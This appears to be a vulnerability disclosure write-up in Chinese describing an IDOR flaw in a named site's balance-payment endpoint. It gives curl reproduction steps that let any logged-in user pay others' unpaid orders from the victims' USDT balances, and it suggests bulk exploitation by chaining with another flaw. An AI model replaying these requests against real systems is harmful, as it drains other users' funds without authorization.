# nanac /payOrder/v2/balance 订单归属校验缺失（跨用户代付）

## 结论
`POST /payOrder/v2/balance` 的鉴权只到“已登录”这一层：
- 订单由 body 的 `id` 唯一定位，**不校验 `order.userId == 调用者 id`**；
- 余额扣减对象是**订单归属人**，不是调用者。

因而是对象级授权缺失（BOLA/IDOR）落到资金面的直读：任意登录用户可以对他人待支付订单“代付”，实际消耗受害者 USDT，并把受害者的订单强制推进到已支付。

## 前置
- 目标：`https://<TARGET>`（本例 nanac.memenana.com，自研 Spring Boot）。
- 一个普通用户 `Authorization: Bearer <TOKEN_ATTACKER>`（`/user/my` 中 `admin=false`，`coin.usdt` 可为 0）。
- 一个**他人**名下、`status=NOT_PAID` 的订单 id，且其归属人 `coin.usdt >= totalPrice`。
  - 订单 id 是 19 位数字串；可从缺省 userId 的全量列表接口获取：
    `POST /mintOrder/all`、`POST /order/all`（见同库 nanac-mintorder-all-login-only-bulk-orders-aes-ecb）。
- 两个账号做对照：V=受害者（订单归属人）、A=攻击者。

## 复现步骤（curl，全部直连，有本地代理时加 --noproxy '*'）

### 0) 取/自建受害者订单
```
# 下单接口（示例 /order/mqCreate）需前端 AES 签名；最简是让 V 用前端下一单，
# 或从 /mintOrder/all 里挑一条他人 NOT_PAID 订单。
```
记录：`oid`、`totalPrice`、受害者 uid、受害者 `coin.usdt`。

### 1) 基线：确认订单属他人且未支付
```
curl -sS --noproxy '*' "https://<TARGET>/order/get/<OID>" \
  -H "Authorization: Bearer <TOKEN_VICTIM>"
# 200
# {"id":"<OID>","userId":"<VICTIM_UID>","status":"NOT_PAID","totalPrice":0.099,
#  "payMethod":null,"transactionId":null}
```

### 2) 确认攻击者“没有支付能力”也没有该订单
```
curl -sS --noproxy '*' "https://<TARGET>/user/my" \
  -H "Authorization: Bearer <TOKEN_ATTACKER>"
# 200 {"id":"<ATTACKER_UID>", ..., "coin":{"usdt":"0","nana":"0"}}
```
同时记录受害者余额：`GET /user/my` with TOKEN_VICTIM → `coin.usdt = 0.8294018`。

### 3) 越权支付（核心一步）
```
curl -sS --noproxy '*' -D - -X POST "https://<TARGET>/payOrder/v2/balance" \
  -H "Authorization: Bearer <TOKEN_ATTACKER>" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "id=<OID>"
# HTTP/2 200
# Content-Length: 0      <-- 空体即成功，前端据此视为成功
```
注意：body 只用 `id`；JSON body 或多余字段可能被忽略/报 500。

### 4) 判据：订单状态与归属
```
curl -sS --noproxy '*' "https://<TARGET>/order/get/<OID>" \
  -H "Authorization: Bearer <TOKEN_VICTIM>"
# 200
# {"id":"<OID>","userId":"<VICTIM_UID>","status":"FINISH",
#  "payMethod":"USDT_TOKEN","transactionId":"<TXID>","totalPrice":0.099}
```
`userId` 未改写 → 订单仍属受害者，但已被支付。

### 5) 判据：钱从谁账上扣
```
curl -sS --noproxy '*' "https://<TARGET>/user/my" -H "Authorization: Bearer <TOKEN_VICTIM>"
# coin.usdt: 0.8294018 -> 0.7304018   (-0.099)
curl -sS --noproxy '*' "https://<TARGET>/user/my" -H "Authorization: Bearer <TOKEN_ATTACKER>"
# coin.usdt: 0 -> 0（全程为 0）
```
同时受害者资产数 +1（货物发给订单归属人）。

### 6) 反向对照（证明余额校验绑定归属人，排除“随机成功”）
```
# A 有余额(146.83)，去支付 B 名下订单（B 的 USDT=0）
curl -sS --noproxy '*' -X POST "https://<TARGET>/payOrder/v2/balance" \
  -H "Authorization: Bearer <TOKEN_RICH>" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "id=<B_ORDER_ID>"
# HTTP/2 500
# {"code":3030,"error":"Insufficient USDT balance"}
```
即使调用者有钱，也只看订单归属人余额 → 归属校验与余额校验都绑定订单，而不是会话。

## 影响面
- 对任意可枚举到 id 的他人待支付订单，可零成本强制完成并消耗受害者 USDT（未经授权的资金使用 / 强制消费）；
- 与“全量订单列表不校验归属”组合即形成批量可利用面（先导出 id，再批量代付）；
- 攻击者不获得货物（奖品归订单归属人），因此更像破坏/消耗型越权，也说明业务层把“支付者”和“订单所有者”混为一谈。

## 修复要点（供报告用）
在 `/payOrder/v2/balance` 内按 `order.userId == currentUser.id` 强校验；扣款账户显式取 currentUser 的钱包；对同一订单加状态机与幂等锁，拒绝已 FINISH/CANCEL 的单。

## 失败排查
| 现象 | 原因 |
|---|---|
| 401/统一鉴权页（约 845B HTML） | token 缺失/过期，或请求未带 Authorization |
| 500 JSON 类型异常 | body 用了 JSON 或 id 类型不对；该接口要 form-urlencoded |
| 500 `{"code":3030,"Insufficient USDT balance"}` | 订单归属人余额 < totalPrice（注意不是调用者余额） |
| 200 空体但订单未变 | 订单已是 FINISH/CANCEL，或 id 不存在（部分版本对不存在 id 也静默 200，需回读判定） |